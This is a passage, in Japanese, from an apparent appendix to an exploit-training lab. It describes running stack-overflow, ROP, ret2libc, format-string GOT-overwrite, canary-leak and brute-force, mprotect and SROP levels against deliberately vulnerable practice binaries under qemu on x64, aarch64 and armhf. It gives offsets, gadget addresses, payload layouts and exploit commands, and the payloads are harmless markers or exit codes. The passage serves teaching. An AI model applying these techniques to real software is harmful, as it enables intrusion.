**3. ゲストのスタックは exec にならない。** qemu-user は `PT_GNU_STACK` の exec ビットを見ず、スタックを `rw-p` でマップする。だから Lv1（`-z execstack` でスタックのシェルコードを走らせる段階）は qemu では SIGSEGV になる。Lv2 以降は ROP / ret2libc なので通る。Lv1 を qemu で見たいなら `mprotect` を挟む形（aarch64 の Lv17 と同じ）に作り替えることになる。

**4. 判定に `PWNED` を使うと偽陽性になる。** Lv1 のペイロードには `PWNED_BY_HELLO_EXPLOIT` がシェルコードの引数として埋まっているので、落ちていても echo にその文字列が出る。`verify_x64.sh` は `uid=` で判定している（aarch64 側で Lv10 を踏んだのと同じ罠）。


**5. Lv1 の代替として「mprotect で NX を外す」段階を足した（Lv17）。** qemu では `-z execstack` が効かないので、NX を残したまま攻撃側が実行時に外す形にした（`hello_mprotect.c` + `levels_x64/lv17_mprotect.py`）。

- `gadget_stack_page`（`push rsp; pop rdi; and rdi, -4096`）で**スタックのページ**を rdi に入れる。スタックのアドレスを知らなくて済む
- libc の `mprotect(page, 0x3000, RWX)` を呼び、`gadget_jmp_rsp`（`jmp rsp`）でペイロード後方のシェルコードへ渡す
- libc のベースは qemu プロセスの maps から取る（本来はリークで取るべきところを、qemu 越しの検証用に便宜的に読んでいる）
- 長さに `0x2000` を使うと 2 バイト目が `0x20`（空白）で scanf に切られる。`0x3000` にしてある。こういう「値の選び方で詰まる」のは aarch64 側の `0x110c` と同じ種類の罠

```console
$ /usr/bin/python3 exploit_x64.py --level Lv17      # mprotect で NX を外す（Lv1 の代替）
PWNED_MPROTECT_X64

$ /usr/bin/python3 exploit_x64.py --level Lv14      # SROP（exit(42) で判定）
SROP_EXIT_42
```

### D.2 x64 ホストで aarch64 を動かす（逆向き）

逆向きも同じ形で通る。CI の `ubuntu-26.04`（x86_64）ジョブが毎回この経路を回していて、実測は **22 段階 PASS + SKIP 1**（SKIP は Lv14 の SROP。理由は 付録D.5。Lv23 追加後の段階数は 23）。

```console
$ # root が無いとこれは入らない（§3 の代案を見てください）
$ sudo apt install -y qemu-user gcc-aarch64-linux-gnu libc6-dev-arm64-cross \
      binutils-aarch64-linux-gnu

$ AARCH64_CC=aarch64-linux-gnu-gcc make aarch64      # README のビルドはこの変数を使う
$ file hello_aarch64                                 # ELF 64-bit LSB pie executable, ARM aarch64
$ qemu-aarch64 -L /usr/aarch64-linux-gnu ./hello_aarch64
```

- 段階ごとの検証はスクリプト側が qemu を前置する（[`aarch64qemu.py`](./aarch64qemu.py)）。`make verify-native` はホストのアーキを判定するので、x86_64 ホストではこれがそのまま逆向きの検証になる
- `SKIP_LEVELS="14" SKIP_REASON="…" ./verify.sh --assert-skips` のように、飛ばす段階と根拠を明示する（根拠は毎回走らせて確かめる）
- **aarch64 ホストでも qemu 経路を試せる**（`HELLO_QEMU=1 ./verify.sh --quick`）。ホストが aarch64 のままだと素で走ってしまうので、ラッパの挙動を確かめるのに使う
- ret2libc のオフセットに使う libc は `aarch64qemu.LIBC_PATH` が候補（`/lib/aarch64-linux-gnu` → `/usr/lib/…` → cross の sysroot）から選ぶ
- `gcc-aarch64-linux-gnu` は resolute で `4:15.2.0-5ubuntu1` 系、`libc6-dev-arm64-cross` も同じ `resolute` リリース（例: `2.43-2ubuntu2cross1`）に存在する（[packages.ubuntu.com/resolute/gcc-aarch64-linux-gnu](https://packages.ubuntu.com/resolute/gcc-aarch64-linux-gnu)）
- 動的リンクは `-L /usr/aarch64-linux-gnu` が要る（x64 ホストに `/lib/ld-linux-aarch64.so.1` は無い）。binfmt に `qemu-aarch64` は登録されるが `-L` を渡せないので、明示的に呼ぶほうが確実

### D.3 32bit ARM（armhf）

この箱（Ampere Altra / aarch64）で実測した手順:

```console
$ arm-linux-gnueabihf-gcc -fno-stack-protector -no-pie -z execstack -O0 -g \
      -o /tmp/hello_armhf hello.c
$ file /tmp/hello_armhf
/tmp/hello_armhf: ELF 32-bit LSB executable, ARM, EABI5 ...
$ /tmp/hello_armhf                       # ネイティブでは動かない
bash: /tmp/hello_armhf: cannot execute: required file not found   (rc=127)
$ echo hello | qemu-arm -L /usr/arm-linux-gnueabihf /tmp/hello_armhf
hello                                    (rc=0)
```

- **ネイティブでは動かない。** CPU が AArch32 を持たないので exec 自体が失敗する（観測したメッセージは `required file not found`。`file` は正しく 32bit ARM と判定しているのに実行できない、という形で出る）
- **`qemu-arm` は入っているが、binfmt には登録されていない。** この箱の `binfmt_misc` にあるのは `qemu-armeb`（big-endian）などで、little-endian の `qemu-arm` は登録されていない。だから `./hello_armhf` を直接叩くのではなく、`qemu-arm -L /usr/arm-linux-gnueabihf` を明示して呼ぶ
**Lv1〜Lv23 を移植してある**（`levels_armhf/`。うち Lv14/Lv18/Lv21 は理由つき SKIP）。aarch64 と同じ並びだが、ARM32 はフレームもコードも別物なので、実測した値を残す。

#### D.3.1 armhf を単独で学ぶときの 5 フェーズ学習ガイド（T153）

armhf 版はすべて `qemu-arm -L /usr/arm-linux-gnueabihf` 越しに動くため、実機 AArch32 が無くても以下の 5 フェーズ順で単独学習できます（手元で穴埋め演習にしたい場合は `python3 tools/make_exercise.py --arch armhf --level Lv1` でスケルトンを出せます）:

1. **フェーズ 1（基礎と緩和策の対照: Lv1〜Lv4・Lv7〜Lv9）**:
   - `make armhf` で全バイナリを生成し、`./exploit_armhf.py --level Lv1`（オフセット 260 → `bx sp` `0x00010488` → スタック上の `exit(7)` シェルコード）から始める。
   - 続けて `Lv2`（PIE 対照: `hello_armhf_aslr` が `SIGSEGV`）、`Lv3`（NX 対照: `hello_armhf_nx` が `SIGSEGV`）、`Lv4`（既定防御フル: `hello_armhf_prot` が第 1 壁の canary `SIGABRT` で止まる）、番外の `Lv7`（`ret2win`）・`Lv8`（`%255s` 幅制限）・`Lv9`（`.bss` グローバル配列）を順に動かして 1 フラグ差の挙動を比較する。
2. **フェーズ 2（情報リークと書式文字列: Lv5・Lv6・Lv12・Lv15・Lv19・Lv22）**:
   - `Lv5`（`%p` 連打の 69 番目 canary・71 番目 PIE 戻り先 → `pie_from_ret` でベース算出）と `Lv6`（`read(2)` の非 NUL 終端で 257B 送信により canary 上位 3B を漏らす）でリークの基本を掴む。
   - 書き込み側は `Lv12`（Full RELRO 下で `.data` の `g_flag` を `%hn` 2 回で `"YES"` に書き換え）→ `Lv15`（Partial RELRO の `printf@got=0x30010` を `system` に差し替え）→ `Lv19`（`%28$s` で GOT を任意読み出し）→ `Lv22`（`-O1 -D_FORTIFY_SOURCE=2` が位置指定 `%N$` と `%n` を abort させる対照）へと進む。
3. **フェーズ 3（NX 回避の ROP・ピボット・静的リンク: Lv10・Lv11・Lv16・Lv17・Lv20）**:
   - ARM32 は `pop {..., pc}` で関数へ飛ぶと `lr` が更新されない制約がある。`Lv10`（libc 内 `pop {r0, r4, pc}` → `puts("/bin/sh")`）と `Lv11`（`armhf_pop_syscall` で `r0` に文字列を積んで `puts@plt`）で 1 段呼び出しを確認する。
   - 多段チェーンは `Lv16`（`.bss` の `g_stage+0xF00` へのスタックピボット）、`Lv17`（`mprotect` でスタックを RWX 化してから `bx sp`）、`Lv20`（静的リンクの `pop {r0,r1,r2,r7,pc}` + `svc #0 ; pop {r0,r7,pc}` で `lr` に頼らず `write` → `exit(7)` を連続実行）で学ぶ。
4. **フェーズ 4（プロセス特性と添字バグ: Lv13・Lv23）**:
   - `Lv13` は fork サーバ相手に 32bit canary の上位 3 バイトを 1 バイトずつ総当たり（最大 3×256 回）で特定する。
   - `Lv23` は範囲検査の無い負の添字 `grid[i]`（CWE-129）で PIE ベースを相殺し、リーク無しで未解決 `fflush@got` の下位 2 バイトを `win` に書き換える。
5. **フェーズ 5（エミュレータ・リンカ配置の限界を測る SKIP 段階: Lv14・Lv18・Lv21）**:
   - 「動かない」で終わらせず、`Lv14`（`qemu-arm -strace` で `rt_sigreturn` が `errno=513` になりフレームを読まない）、`Lv18`（`qemu-arm` のゲスト PIE ベース固定）、`Lv21`（`.rel.plt` と `.bss` の 130KB ギャップによる `DT_VERSYM` 範囲外参照 `SIGSEGV`）を実測コードで確認する。

| 段階 | 相当 | 題材 | 実測 |
| --- | --- | --- | --- |
| Lv1 緩和なし | Lv1 | `hello_armhf` | 260 バイトで `lr` を奪い `bx sp` → スタック上のコード（exit 7）|
| Lv2 PIE の対照 | Lv2 | `hello_armhf_aslr` | No PIE は固定アドレスで通る／PIE は同じペイロードで `rc=-11`。qemu はゲスト ASLR を効かせないので「PIE の効果」として扱う |
| Lv3 NX の対照 | Lv3 | `hello_armhf_nx` | execstack は走る／NX は `rc=-11` |
| Lv4 既定防御（全部入り）| Lv4 | `hello_armhf_prot` | Lv1 と同じ手は canary で止まる（`*** stack smashing detected ***`、rc=-6）|
| Lv5 書式文字列リーク | Lv5 | `hello_armhf_fmt` | 素の `%p` 69 番が canary、71 番が PIE 戻り先。同じプロセスに撃ち直す |
| Lv6 read のリーク | Lv6 | `hello_armhf_read_def` | NUL 終端しないので 257 バイトで canary の残りが漏れる |
| Lv7 番外（ret2win）| Lv7 | `hello_armhf_win` | canary 無し・No PIE なので offset 264 に `win`（`0x10514`）|
| Lv8 番外（安全な書き方）| Lv8 | `hello_armhf_safe` | `%255s` なら 300/4096 バイトでも 255 文字で切り詰め |
| Lv9 番外（グローバル）| Lv9 | `hello_armhf_global` | 溢れるが落ちない（300/4096 とも exit 0）|
| Lv10 ret2libc | Lv3 後半 | `hello_armhf_read` | `pop {r0, r4, pc}`（`0x723f4`）→ `puts(/bin/sh)`。libc base は maps から |
| Lv11 ROP チェーン | Lv11 | `hello_armhf_read` | 引数を積んでから libc の `puts` を呼ぶ（Lv10 は `system` 直呼び）|
| Lv12 書式文字列の書き込み | Lv12 | `hello_armhf_fmt_write` | Full RELRO なので GOT は書けない。アプリのデータ `g_flag` を `%hn` で `"NO"` → `"YES"` にする |
| Lv13 fork canary | Lv13 | `hello_armhf_fork` | 3 バイト × 平均 128 回（実測 2.3 秒）|
| Lv14 SROP（**SKIP**）| Lv14 | `hello_armhf_win` | `rt_sigreturn` が `errno=513` を返して SIGSEGV（qemu がフレームを読まない） |
| Lv15 部分 RELRO の GOT | Lv15 | `hello_armhf_fmt_lazy` | `%hn` 2回で `printf@got` → `system` |
| Lv16 ピボット | Lv16 | `hello_armhf_pivot` | 保存 lr を奪い、`mov sp, r0` で sp を .bss の2段目チェーンへ。`_dl_fixup` が下方向に作業領域を使うので 4KB 取り、チェーンは `+0xF00` に置く |
| Lv17 NX 解除 | Lv17 | `hello_armhf_nx` | ROP で `mprotect(sp のページ, 0x3000, 7)` → `bx sp` でスタック上のコード（exit 7）。mprotect 無しの対照は SIGSEGV |
| Lv18 PIE 部分書き換え（**SKIP**）| Lv18 | `hello_armhf_fmt` | `%71$p` が3回とも同値＝qemu はベース固定で総当たり不可 |
| Lv19 `%s` 任意読み | Lv19 | `hello_armhf_fmt_lazy` | GOT を読んで libc base を出す（maps と照合）|
| Lv20 静的リンク | Lv20 | `hello_armhf_static` | `pop {r0,r1,r2,r7,pc}` + `svc #0` で `write(1, msg, …)` → `exit(7)` |
| Lv21 ret2dlresolve（**SKIP**）| Lv21 | `hello_armhf_pivot` | `.rel.plt`(0x10370) と `.bss`(0x30044) が約130KB 離れ、reloc_arg が届かない（pwntools も組めない） |
| Lv22 FORTIFY | Lv22 | `hello_armhf_fmt_fortify` | 素の `%p` は通る（canary は 68 番）／位置指定は `invalid %N$ use`／`%n` は `%n in writable segments` で abort |
| Lv23 範囲検査の無い添字 | Lv23 | `hello_armhf_idx` | `grid[i]` の i を検査しない。相対インデックスで未解決 GOT を書き換え（実測: GOT `0x400508` → win `0x400690`、下位 2 バイト） |

> ⚠️ Lv16 の長さは `0x2000` ではなく **`0x3000`**。`0x2000` は `00 20 00 00` で **0x20（空白）を含み、`scanf("%s")` がそこで切れる**（実測で SIGSEGV）。

```console
$ make armhf && ./verify_armhf.sh
PASS Lv1
...
SKIP Lv14  (qemu-arm が rt_sigreturn を自分で処理するため実演できない)
...
Lv1 10回: 10/10
Lv5 10回: 10/10
PASS=19 FAIL=0 SKIP=3
```

- **Lv1（緩和策なし）**: オフセットは **260**。`char buf[256]` に対して保存 `lr` が buf+260（`pop {r4, pc}` の pc）。cyclic を食わせて `qemu-arm -g` + `gdb-multiarch` で `pc = 0x63616170` を見て `cyclic_find` で確定した（**x64 の Lv1 は 264、aarch64 の Lv1 も 264**。ここに出てくる 72 は Lv13/Lv18 の fork 題材の `buf`→canary の距離、272 は Lv11 の `read` 版の戻り先で、**別の段階・別の用途の値**）
- **buf のアドレスは書けない**: qemu のゲストスタックは `env={}` で固定（`0x40800c90`、3/3 同値）だが、この値には `0x0c` が入っていて **`scanf("%s")` がそこで入力を切る**（空白扱い）。だから `gadgets_armhf.S` の `bx sp` ガジェット（`-no-pie` で `0x00010488`、空白バイト無し）に戻し、`pc` を pop した直後の sp = buf+264 に置いたコードへ飛ばす。アドレスは `arm-linux-gnueabihf-nm` で照合していて、ずれたら段階が FAIL する
- **コードは `exit(7)` するだけ**（12 バイト）。理由は2つ:
  - 題材は `while (scanf(...) == 1)` なので main が戻るのは EOF のときだけ。シェルを execve しても、その時点で stdin が閉じていてコマンドを送れない
  - **marker 文字列を `write()` すると偽陽性になる**。marker をペイロードに置くことになり、題材の `printf("%s\n", buf)` が先にそのまま出力してしまうので、実行していなくても「成功」に見える（実際に2回踏んだ）。終了コード 7 なら取り違えようがない
- **空白バイトとの戦い（ARM モード `.arm`）**: ARM 命令列として組む場合、`mov r2, #15`（write の長さ）は **Rd=2 なので必ず `0x20` が入る**。1個だけの `pop {r2}` は gas が `ldr r2, [sp], #4`（Rt=2 → 0x20）にする。`pop {r2, r3}` は reglist が `0x0c`（CR）になる（いずれも `.arm` エンコーディングでの話。Thumb では命令バイト列が変わる）。`pop {r2, r8}` なら `0x0104` で空白が消える —— ただし長さワードの位置を命令列に合わせて手で持つ必要があり、`mov r0, #7` を1行足しただけで 4 バイトずれて `write(1, …, 0)` になった（`-strace` で発見）。最終的には **長さを扱わない `exit(7)` だけ**にして、この種の脆さを消した
- **Lv2（PIE の対照）**: No PIE なら固定アドレスで走る（exit 7）が、PIE 版（`hello_armhf_aslr`）は同じペイロードで `rc=-11`。**これは PIE の効果であって ASLR ではない** —— qemu-arm はゲストの ASLR を効かせない（PIE ベース `0x40050d`、libc の `printf` `0x4089dce5` が 5/5 同値、`setarch -R` でも同じ）。「毎回アドレスが変わる」ことは qemu 上では観察できないので、段階の名前もそのように書いてある
- **Lv3（NX の対照）**: `-z execstack` 版は走る（exit 7）が、`hello_armhf_nx` は同じペイロードで `rc=-11`（NX が効いている）。回避は Lv10（ret2libc）と Lv17（`mprotect` で NX を外す）で示す
- **Lv10（ret2libc で NX を回避）**: スタックを実行せず、libc 内の `pop {r0, r4, pc}`（オフセット `0x723f4`）へ戻して `puts` に libc 内の `/bin/sh` を渡す。出力に `/bin/sh` が出るのが証拠（**ペイロードに文字列を入れていない**ので echo による偽陽性にならない）
- **Lv10 の題材だけ `read(2)` 版**（`hello_armhf_read`）にしてある。`scanf("%s")` 版では libc のアドレスに空白バイト（0x0a / 0x0c など）が入った環境で入力が切れる —— CI のランナーでは libc base が `0x41050000` になり、`puts` の下位バイトが 0x0a になった（手元は `0x40860000` で全部きれいだった）。`read` なら生バイトを置けるので環境差に強い
- **フレームは 4 バイトずれる**: `read` 版は局所変数が1つ増えて `vuln` の epilogue が `add r7, r7, #264 ; mov sp, r7 ; pop {r7, pc}` になり、pc は buf+268 ではなく **buf+264** から読まれる（実測: 264 に書いた値が pc になった）
- **ARM の落とし穴**: `pop {…, pc}` で関数へ「飛ぶ」と `lr` は直前の値のままなので、その関数が戻るときの戻り先が**ゴミ**になる（x86 のようにスタックの次へは戻らない）。多段チェーンには `lr` を設定できるガジェットが要るが、libc には `pop {r0, lr, pc}` 系が**無い**（5通り探して確認、あるのは `pop {r0, r4, pc}` だけ）。だから Lv4 は1回呼んで出力を証拠にし、そのあとのクラッシュ（`rc=-11`）は想定内
- **libc のベースは `/proc/<pid>/maps` から取る**（qemu はゲストのライブラリを自分の maps に見せる）。手元の固定値 `0x40860000` を焼き込むと CI の `0x41050000` で壊れる
- **Lv5（書式文字列で canary と PIE を漏らす）**: 題材は `hello_armhf_fmt`（`printf(buf)`、canary 有効 / PIE / NX / full RELRO）。素の `%p` 連打で **69 番目が canary**（下位バイト 0x00）、**71 番目が vuln の戻り先**（PIE 内）。戻り先からベースを引いて（実測オフセット `0x7a3`）`win` へ戻す
- **canary はプロセスごとに違う**ので、リークしたのと**同じプロセス**にペイロードを撃つ（別プロセスに撃つと必ず外れる。実際に踏んだ）
- **canary の4バイトに空白が入ると `scanf("%s")` が切れる**。canary は毎回変わるので、切れる値が出たらプロセスごとやり直す（実測では 1〜3 回で当たる）
- **Lv6（入力が `read` だと canary が漏れる）**: 題材は `hello_armhf_read_def`（`read(0, buf, 512)` + `printf("%s\n", buf)`、canary / PIE / NX / full RELRO）。`read` は NUL 終端しないので printf が buf の先まで読む。実測の2段階:
  - **256 バイト送る** → canary の下位バイトが 0x00 なので、出力はちょうど 257 バイト（256 + `\n`）で止まる
  - **257 バイト送る**（下位バイトを `A` で潰す）→ 止まらず3バイト伸びて、**canary の残り3バイトが漏れる**（canary = `0x00 | (漏れた3バイト << 8)`）
- **Lv15（部分 RELRO の GOT 書き換え）**: 題材は `hello_armhf_fmt_lazy`（部分 RELRO / canary 無し / No PIE）。`printf@got`（`0x30010`）に `system` を `%hn` 2回で書く。書き込み先のアドレスは buf+96 に置き、位置指定は **`%28$`（buf+96）/ `%29$`（buf+100）**（実測）
  - **最初の `%hn` は素で書くと 0 が入る**（その時点で出力 0 文字）。0x4089 を書くには先に 0x4089 文字を出す必要があり、`%16521c` のような非位置指定を先に置くと glibc が `invalid %N$ use` で abort する。位置指定の幅 `%29$16521c` で確保する
  - 書き換えた後、`echo${IFS}PWNED_ARMHF_LV15` を送ると `system` が `echo PWNED_ARMHF_LV15` として実行する（空白を含まないので `scanf("%s")` で切れない）
- **Lv13（fork サーバの canary 総当たり）**: 題材は `hello_armhf_fork`（「長さ2バイト＋本体」のバイナリ入力、`char buf[64]` に memcpy、canary 有効）。canary は fork で子にコピーされるので子ごとに同じ値 → 「間違うと `child signal 6`／当たると `child exit 0`」で1バイトずつ確定できる。32bit の canary は4バイトで LSB が `0x00` と分かっているので **3バイト × 平均128回**（実測 2.3 秒）
- **Lv20（静的リンクで syscall 直叩き）**: 題材は `hello_armhf_static`（`-static -no-pie`）。`gadgets_armhf.S` に足した `armhf_pop_syscall`（`pop {r0, r1, r2, r7, pc}`）と `armhf_svc_continue`（`svc #0 ; pop {r0, r7, pc}`）で、`write(1, <台帳の marker>, その長さ)` → `exit(7)` を積む。証拠は marker の出力と **exit(7)** の両方
  - **Lv4 で多段が組めなかった制約を、ここで回避している**。関数へ飛ぶと `lr` が汚れて戻れないが、`svc #0` を使うチェーンは `lr` を必要としない
  - 静的リンクなので `checksec` は canary を `yes` と報告する（libc.a の `__stack_chk_fail` が見えるため）。題材の関数にはカナリアが入っていない —— 台帳にもその旨を書いてある（付録C の「checksec を信じすぎない」と同じ）
- **Lv19（`%s` で任意の場所を読む）**: 同じ題材で、書式文字列の後ろに GOT のアドレスを置き `%28$s` で読む。漏れた値を「libc のシンボルのオフセット」で引いて libc ベースを出し、**`/proc/<pid>/maps` のベースと一致するか検算**する
  - **未解決の GOT を読むと PLT のスタブが返る**。部分 RELRO（lazy）だと、まだ呼ばれていない関数の GOT には `0x000103ec` のような PLT 側の値が入っている（`puts` で実際に踏んだ）。だから「すでに呼ばれた関数（setvbuf / printf / scanf）」から順に試す
  - 出力の**先頭4バイトが漏れた値**（`%s` の結果）。漏れが 3 バイトで終わる（アドレスに 0x00 がある）場合は次の候補へ進む
- **Lv12（書式文字列でアプリのデータを書き換える）**: 題材は `hello_armhf_fmt_write`（Full RELRO / canary 有り）。GOT は起動時に読み取り専用になるので書けず、代わりにアプリのデータ `g_flag` を `%hn` で `"NO"` → `"YES"` にする。書き込み先のアドレスをペイロードに置くので、PIE のベースを先に漏らす。
  - **対照は静的性質で示す**: `hello_armhf_fmt_full`（`-Wl,-z,relro,-z,now`）は PIE なので、同じペイロードを撃つにはベースを漏らし直す必要がある。代わりに「Full RELRO 版では `.got` が `PT_GNU_RELRO` の範囲に入る（＝起動時に読み取り専用）」ことを readelf で確かめる（`tests/test_relro_control.py`。部分 RELRO 版では `.got` が範囲外＝書けることも同時に見る）
- **ret2dlresolve は armhf で未移植**（aarch64 / x64 にはある）。理由と、実際に試したことを残す:
  - 偽の `Elf32_Rel` / `Elf32_Sym` / 文字列を置く場所が要る。定石はスタック。**ゲストのスタックは `maps` に名前付きでは出ない**（`[stack]` に見えるのはホストのもので、ゲストのぶんは `0x40001000-0x40801000 rw-p` の 8MB の**名前の無い**匿名領域として現れる。実測: ゲストの `sp=0x40800090` で、この領域の上端の内側）。名前が無いので他の匿名領域と区別が付かず、アドレスは上端からの差分でしか当てにできない
  - 書ける領域は `.got` のページ（`0x30000-0x31000`）だけ。そこへ書くには先に `read` を ROP で呼ぶ必要がある（`armhf_pop_syscall` / `armhf_svc_continue` で組める）
  - そのうえで `plt0`（`hello_armhf_pivot` の `.plt` = `0x103c4`）に `r0 = reloc_arg` を渡す定石を試したが、**`r0 = reloc_arg` でも `r1 = reloc_arg` でも SIGSEGV**（glibc 2.43 / armhf、qemu 越し）。ARM の遅延解決の呼び出し規約が古典的な解説どおりには動かず、ここで止めた。**測った事実として「動かなかった」を残す**（推測で「できるはず」とは書かない）

### D.4 qemu 越しのデバッグ

`gdb-multiarch` を使う。`qemu-x86_64 -g 1234 ./hello` で待たせて、別端末から `gdb-multiarch -ex 'target remote :1234' ./hello` で繋ぐ。pwntools から叩くときは `process(["qemu-x86_64", "-L", "/usr/x86_64-linux-gnu", "./hello"])` の形にする。

### D.5 qemu 越しの検証をどこまで信用するか

この箱には素の x86_64 ホストが無いので、x64 の段階は qemu-user 越しに回している（armhf はネイティブ実行自体が不可、aarch64 は逆方向の確認で qemu を使う）。**手法の理解には十分だが、カーネルや libc の「環境の事実」はそのまま持ち出せない。** 実測して線を引いた。

**この節が「qemu では〜」の正**。本文の各節には「その段階にとって何が起きるか」だけを1行で残し、測定値と理由はここに置く（同じ説明を本文と付録の両方に書かない）。

**信用してよい**

- ROP の組み立て、リーク → ベース算出 → ret2libc の流れ、段階どうしの比較。ゲストの `maps` には `[stack]` / `[vdso]` / `[vsyscall]` も見えている（実測）ので、メモリ配置を読む手順はそのまま使える
- `setarch -R`（ADDR_NO_RANDOMIZE）で ASLR を止めた状態の再現性。ゲストのスタックは 3 回とも `0xfffff71edc60` で一致した（付録A の `0xfffff71edd50` とは起動条件が違うだけで、同じ `setarch -R` でも環境変数の長さで数十バイト動く）。`qemu -g` で gdbstub を付けた状態でも同じ値だったので、**デバッグ用の計測はそのまま信用できる**
- ゲストの libc のベースを `/proc/<pid>/maps` から取る方法（`/usr/x86_64-linux-gnu/lib/libc.so.6` として見える）

**条件付き**

- アドレスを決め打ちする段階。ネイティブで `aslr=False` を使っていたところは `setarch -R` + qemu の固定配置になる。**この固定値はネイティブの値とは違う**ので、qemu 用の値として扱うこと
- libc のオフセット。cross の libc は別ビルドなので、ホストのディストロ向けに較正した `LIBC_RET_OFF = 0x2a601` は使えなかった（実測）。ベースは maps から取り、オフセットは「その libc のもの」として扱う

**信用しない**

- **スタックの実行可否。** qemu は `PT_GNU_STACK` の exec ビットを見ず、ゲストの `[stack]` を `rw-p` でマップする。`-z execstack` の Lv1 は実演できない（実行すると SIGSEGV）。代わりに `mprotect` で外す `Lv17` を置いた
- **ASLR のエントロピー。** qemu の配置規則であってカーネルの ASLR ではない。有効時は上位ビットだけ動き、下位 16 ビットは 3 例とも同じだった。ここから「総当たりの難しさ」を論じてはいけない
- **逆向き（aarch64 を x86_64 ホストで）は 22/23（SKIP 1）。** CI の実測（ubuntu-26.04）では 22 段階が PASS、確率系は各 10/10。落ちるのは Lv14（SROP）だけで、qemu 側の `rt_sigreturn` がホストカーネルと違う扱いをするらしく 3/3 失敗（機構は未特定）。`SKIP_LEVELS="14"` で理由つきの SKIP にしてある。Lv2（PIE の対照）は一時期 SKIP にしていたが、原因はゲスト PIE の固定ではなく **qemu が遅くて pwntools のタイムアウト殺し（`-9`）になること**だった。`recvall(timeout=10)` と「`-9` は判定しない・最大3回」に直したら 3/3 通ったので SKIP を外した — SKIP の根拠は `--assert-skips` で毎回取り直している。
- **ゲストの PIE のベースは固定。** `qemu-x86_64` は PIE のゲストを `0x555555556000` に置き、ASLR を有効にしても動かない（実測 5/5 で同一、`/proc/<pid>/maps` とも一致）。ホストの libc・ld.so・スタックは動くので、**ゲストの実行ファイルだけが固定**という状態になる。影響は2つ。(1) Lv15 はリークを書いてあるが値が毎回同じになる（スクリプトは固定値を使わずリークから引く形にしてある）。(2) Lv18（戻り先の下位 2 バイトを書き換える段階）は、qemu ではベースが固定なので **候補 1 つで当たる**。ネイティブではベースが動くので 16 通り必要で、そこでは fork サーバが効く（実測: ネイティブ 20 回で 11 通りのベース）
- **SROP は qemu 越しでも通る（実測、ただし条件つき）。** `sigframe_dump_x64.c` で実フレームをダンプすると、レイアウトはカーネルと同じだった（`pretcode` の直後が `ucontext`、`mcontext` は uc+40、`RIP` はフレーム+176、`RSP` は +168、`fpstate` ポインタは +232）。自作フレームで `exit(42)` まで通した（[D.6](#d6-x64-の-srop-段階qemu-越しに通した)）。条件は2つで、**フレームの `cs`/`ss` に `0x33`/`0x2b` を入れる**ことと、**フレームを `rsp-8` の位置に置く**こと。どちらも外すと qemu 本体が `assertion failed: (cpu == current_cpu)` で落ちる（qemu 10.2.1 のバグ。`linux-user/i386/signal.c` の `restore_sigcontext` がセグメントセレクタを検証せず `#GP` → `longjmp` するため。手元では「不正セレクタは badframe = SIGSEGV」に直すパッチを当てて確認した）
- **core ダンプ。** qemu は `qemu_*.core` を吐く（誤ってコミットしたので `.gitignore` に `*.core` を足した）。ネイティブの core 解析手順とは別物として扱う
- **性能・タイミング依存の攻撃。** qemu は遅いので、競合に依存する手法は挙動が変わりうる。**未検証**

**armhf（`qemu-arm`）で効いてくる制約**（段階ごとの実測は [D.3](#d3-32bit-armarmhf)）

- **ネイティブ実行は不可。** この箱の CPU は AArch32 非対応で rc=127。全部 `qemu-arm -L /usr/arm-linux-gnueabihf` 越しになる
- **ゲストの ASLR は効かない。** PIE ベース `0x40050d`、libc の `printf` `0x4089dce5`、スタックの `buf` が 5/5 同値（`setarch -R` でも同じ）。だから armhf の Lv2 は「ASLR の段階」ではなく **PIE の対照**として作ってある
- **ゲストのスタックは `maps` に名前付きで出ない。** `[stack]` はホストのもので、ゲストのスタックは `0x40001000-0x40801000` の匿名 8MB 領域の中にある（実測: ゲスト `sp=0x40800090`）。名前からアドレスを引けないので、ret2dlresolve（Lv21）の偽構造体をスタックに置く道は採らず、実際に成立しなかった理由は `.rel.plt` と `.bss` の距離（実測 `0x1fcd4`）と pwntools が ROP を組めないことの2つ（[D.3](#d3-32bit-armarmhf)）
- **`rt_sigreturn` が実装されていない。** `r7=173` で `svc #0` を撃つと `-strace` に `rt_sigreturn((nil)) = -1 errno=513 (Successful exit from sigreturn)` の後 SIGSEGV。SROP（Lv14）は作っていない
- **`checksec` が ARM32 の ELF を読めない版がある。** GitHub ランナー（両アーキ）で `checksec --file=hello_armhf --output=json` が exit 2。armhf は `readelf` で自前に判定している（`levels_armhf/common.py` の `elf_facts`）

**aarch64 を qemu で**（`HELLO_QEMU=1`、CI の逆向きジョブ）

- **Lv14（SROP）だけ落ちる。** `rt_sigreturn` の扱いがホストカーネルと違い、3/3 失敗（機構は未特定）。CI は `SKIP_LEVELS="14"` + `--assert-skips`
- それ以外は 21/22 が通り、確率系も各 10/10。**ゲストの ASLR・スタックの実行可否・core は上と同じ理由で信用しない**

### D.6 x64 の SROP 段階（qemu 越しに通した）

> 原論文: **Erik Bosman & Herbert Bos, "Framing Signals — A Return to Portable Shellcode" (IEEE S&P 2014, DOI `10.1109/SP.2014.23`)**

題材は `hello_srop`（`read(0, buf, 2048)`、`buf` は 256 バイト、NX 有効・No PIE・カナリア無し）。`levels_x64/lv14_srop.py` が通すと終了コードが **42** になる（`exit(42)` が走ったこと自体が、フレームで全レジスタを復元できた証拠）。

チェーンは3手。`pop rax ; ret` で `rax = 15`（`rt_sigreturn`）を入れて `syscall ; ret` を叩き、その直後に sigframe を置く。ガジェットは題材が No PIE なので **`gadgets.S` が供給するバイナリ内の固定アドレス**（`0x4011bc` / `0x4011c2`）を使う。libc から `syscall ; ret` / `pop rax ; ret` を探すやり方は libc のビルド次第で見つからず、実際に CI の ubuntu-26.04 の libc には `pop rax ; ret` が無くて落ちた（付録C）。

```text
A*264 | pop rax | 15 | syscall ; ret | sigframe
                                  ↑ rt_sigreturn は rsp-8 をフレーム先頭とみなす
```

フレームのオフセットは実測値（`sigframe_dump_x64.c` で確認）。**どこを起点に数えるかを混ぜると 48 バイトずれる**ので、段階の実装（`levels_x64/lv14_srop.py`）と同じ起点で書く。フレーム先頭から `ucontext` が +8、`mcontext`（= `uc` + 40）が +48。`mcontext` 起点では `RDI` が +64、`RAX` が +104、`RIP` が +128、セレクタ（`cs`/`gs`/`fs`/`ss` の順に uint16）が +144 なので、**フレーム先頭からは `RDI` +112、`RAX` +152、`RIP` +176、セレクタ +192** になる。

ここで2つ踏んだ。

